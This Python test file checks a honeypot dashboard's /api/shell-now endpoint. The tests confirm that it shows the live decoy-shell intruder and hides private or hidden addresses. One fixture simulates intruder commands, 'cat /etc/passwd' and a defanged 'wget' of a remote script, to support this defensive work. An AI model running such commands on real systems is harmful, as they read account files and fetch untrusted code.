"""Is an intruder on a decoy shell now? /api/shell-now, the pill every shell page shows and the band on
the home page.

The endpoint answers from the same cached build as /api/screen. It must carry the shown fields only:
the visitor's address in full with the key the server minted for /ip/{key}, never a hidden address,
an address in a hidden network or a private one, even when those are the newest sessions.
"""
import json
import os
import re
import tempfile
import time
import unittest
from pathlib import Path

from fastapi.testclient import TestClient

from uninvited.app import Hub, build_app
from uninvited.core import Config, Knock
from uninvited.feeds import FeedCache
from uninvited.keys import KEY_RE
from uninvited.store import Store

NOW = int(time.time())
SRC = "45.33.32.77"
HIDDEN = "203.0.113.45"
NEIGHBOUR = "203.0.113.46"          # in the hidden address's /24
PRIVATE = "192.168.1.50"
ROOT = Path(__file__).resolve().parent.parent
FIELDS = {"live", "since", "last_ts", "commands", "loader", "country", "iso", "ip", "key", "recent"}


def shell(store, ip, ts, cmds, iso="DE", country="Germany"):
    k = Knock(proto="TNET", ip=ip, port=23, ts=ts, username="root", password="root")
    k.iso, k.country = iso, country
    k.detail = {"emulated": "linux-shell",
                "shell": [{"cmd": c, "out": "", "honey": False, "prompt": "root@mail:~#"} for c in cmds]}
    k.lines = [("shell", c) for c in cmds]
    store.record(k)


class Base:
    sessions: tuple = ()

    @classmethod
    def setUpClass(cls):
        global NOW
        NOW = int(time.time())          # read when the class runs, not when the suite imports it
        tmp = tempfile.mkdtemp()
        db = os.path.join(tmp, "t.db")
        cls.cfg = Config({"database": db,
                          "services": [{"proto": p, "port": port} for p, port in
                                       (("SSH", 22), ("TNET", 23), ("IIS", 8086), ("HTTP", 80))],
                          "dashboard": {"hide": [HIDDEN]}})
        cls.store = Store(db)
        for ip, ago, cmds in cls.sessions:
            shell(cls.store, ip, NOW - ago, cmds)
        cls.feeds = FeedCache(db)
        cls.feeds.refresh()
        cls.client = TestClient(build_app(cls.cfg, cls.store, Hub(cls.cfg, cls.store), cls.feeds))

    @classmethod
    def tearDownClass(cls):
        cls.store.close()

    def now(self):
        r = self.client.get("/api/shell-now")
        self.assertEqual(r.status_code, 200, r.text)
        self.assertEqual(r.headers.get("cache-control"), "no-store")
        return r, r.json()


class LiveTests(Base, unittest.TestCase):
    # the public intruder typed 50 s ago; a hidden one, its neighbour and a private one typed later
    sessions = (
        (SRC, 50, ("uname -a", "cat /etc/passwd", "wget hxxp://198.51.100.9/x.sh", "id", "w")),
        (HIDDEN, 20, ("whoami",)),
        (NEIGHBOUR, 15, ("ls",)),
        (PRIVATE, 10, ("pwd",)),
    )

    def test_the_shape(self):
        _r, d = self.now()
        self.assertEqual(set(d), FIELDS)
        self.assertIs(d["live"], True)
        self.assertEqual(d["ip"], SRC)
        self.assertTrue(KEY_RE.fullmatch(d["key"] or ""), d)
        self.assertEqual(d["country"], "Germany")
        self.assertEqual(d["iso"], "DE")
        self.assertEqual(d["commands"], 5)
        self.assertIsInstance(d["since"], int)
        self.assertIsInstance(d["last_ts"], int)
        self.assertTrue(all(isinstance(c, str) for c in d["recent"]))
        self.assertLessEqual(len(d["recent"]), 4)
        self.assertEqual(d["recent"][-1], "w")

    def test_the_key_opens_the_visitor_page(self):
        _r, d = self.now()
        page = self.client.get(f"/ip/{d['key']}")
        self.assertEqual(page.status_code, 200)
        self.assertIn(SRC, page.text)

    def test_no_hidden_or_private_address(self):
        r, d = self.now()
        for bad in (HIDDEN, NEIGHBOUR, PRIVATE, "203.0.113", "192.168.", "whoami", "pwd"):
            self.assertNotIn(bad, r.text, bad)
        self.assertNotIn("198.51.100.9", json.dumps(d))          # an address the visitor typed is cut

    def test_the_answer_is_the_cached_console(self):
        """The same build as /api/screen: the two agree on the session."""
        _r, d = self.now()
        scr = self.client.get("/api/screen").json()
        self.assertEqual(scr["session"]["ip"], d["ip"])
        self.assertEqual(scr["last_ts"], d["last_ts"])


class IdleTests(Base, unittest.TestCase):
    sessions = ((SRC, 3 * 3600, ("uname -a",)),)

    def test_nobody_on(self):
        _r, d = self.now()
        self.assertEqual(set(d), FIELDS)
        self.assertIs(d["live"], False)
        for k in ("ip", "key", "country", "iso", "since"):
            self.assertIsNone(d[k], k)
        self.assertEqual(d["recent"], [])
        self.assertEqual(d["commands"], 0)
        self.assertEqual(d["last_ts"], NOW - 3 * 3600)


class OnlyHiddenTests(Base, unittest.TestCase):
    sessions = ((HIDDEN, 20, ("whoami",)), (PRIVATE, 10, ("pwd",)))

    def test_a_hidden_intruder_is_not_announced(self):
        r, d = self.now()
        self.assertIs(d["live"], False)
        self.assertIsNone(d["ip"])
        for bad in (HIDDEN, PRIVATE, "whoami", "pwd"):
            self.assertNotIn(bad, r.text, bad)


class PageTests(Base, unittest.TestCase):
    sessions = ((SRC, 50, ("uname -a",)),)

    def test_the_home_page_has_the_band(self):
        html = self.client.get("/").text
        self.assertIn("data-shell-now", html)
        for el_id in ("shnow-ip", "shnow-cc", "shnow-n"):
            self.assertIn(f'id="{el_id}"', html)
        band = re.search(r'<div class="shnow" data-shell-now hidden>.*?</div>', html, re.S).group(0)
        self.assertIn('href="/live"', band)
        self.assertNotIn("style=", band)

    def test_every_shell_page_asks_for_the_pill(self):
        js = (ROOT / "static" / "ds" / "chrome.js").read_text(encoding="utf-8")
        self.assertIn("'/api/shell-now'", js)
        self.assertIn("visibilitychange", js)
        self.assertIn("20000", js)
        self.assertNotIn("innerHTML", js)
        css = (ROOT / "static" / "ds" / "shell.css").read_text(encoding="utf-8")
        self.assertIn(".shellnow {", css)


if __name__ == "__main__":
    unittest.main()
